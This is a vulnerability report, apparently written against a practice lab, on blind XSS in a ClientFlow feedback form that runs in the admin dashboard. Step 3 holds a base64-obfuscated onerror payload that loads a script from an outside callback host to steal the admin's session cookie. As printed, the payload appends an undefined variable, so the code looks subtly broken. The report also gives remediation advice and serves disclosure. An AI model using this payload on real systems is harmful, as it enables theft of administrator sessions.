## Title
Blind XSS - ClientFlow Account Management
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://clientflow.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the **Your feedback** field at `https://clientflow.pwnedbox.site/feedback.php`. Malicious feedback executes JavaScript when it appears in the submissions list at `https://clientflow.pwnedbox.site/admin/dashboard.php`.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://clientflow.pwnedbox.site/` and create an account.
2. From the account page, select **Delete account** to reach the feedback form.
3. Select **Website feedback** and enter the following payload in **Your feedback**:

   ```html
   "><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8veHNzLnJlcG9ydC9jL3NhdHlhYnJhdGFiZWhlcmE2MDE2NSI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChoKTs&#61; onerror=eval(atob(this.id))>
   ```

4. Click **Send feedback**.
5. Sign in at `https://clientflow.pwnedbox.site/admin/login.php` and open the admin dashboard.
6. Check the XSS reporting dashboard for a callback from `https://clientflow.pwnedbox.site/admin/dashboard.php`. The callback details include the JavaScript-readable `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. ClientFlow homepage and account creation link.

<img width="1920" height="967" alt="1" src="https://github.com/user-attachments/assets/41fcabf0-74c8-46e0-9223-74a9d85347e6" />

2. Account registration form.

<img width="1920" height="968" alt="2" src="https://github.com/user-attachments/assets/963505fe-bf76-4d1e-aec2-0ad7d9fedb9d" />

3. Account page showing the delete account option.

<img width="1920" height="970" alt="3" src="https://github.com/user-attachments/assets/7bc38b6b-2e62-4e84-99cc-ef2730d2f7b2" />

4. Feedback form containing the payload after account deletion.

<img width="1920" height="968" alt="4" src="https://github.com/user-attachments/assets/08dda77e-fa82-40f9-929b-1556f75c751b" />

5. Feedback submission confirmation.

<img width="1920" height="967" alt="5" src="https://github.com/user-attachments/assets/8e28701b-3795-46aa-871d-136528e117e1" />

6. Admin sign-in page.

<img width="1920" height="968" alt="6" src="https://github.com/user-attachments/assets/14336b18-8e91-45fd-be9a-c0e214a19680" />

7. Admin dashboard showing the submitted feedback.

<img width="1920" height="970" alt="7" src="https://github.com/user-attachments/assets/4fe0822f-ca52-45d3-95a2-27fec4aa04fb" />

8. XSS reporting dashboard showing a callback from the admin dashboard.

<img width="1920" height="971" alt="8" src="https://github.com/user-attachments/assets/011da825-7c90-4fe3-9901-523d0ef29d8a" />

9. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="972" alt="9" src="https://github.com/user-attachments/assets/d051caa7-5923-4594-9318-7b1d8824ade0" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can execute JavaScript in an administrator's browser when the feedback appears on the dashboard. The script can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to feedback displayed in admin views.
2. Render feedback as text rather than HTML.
3. Set session cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
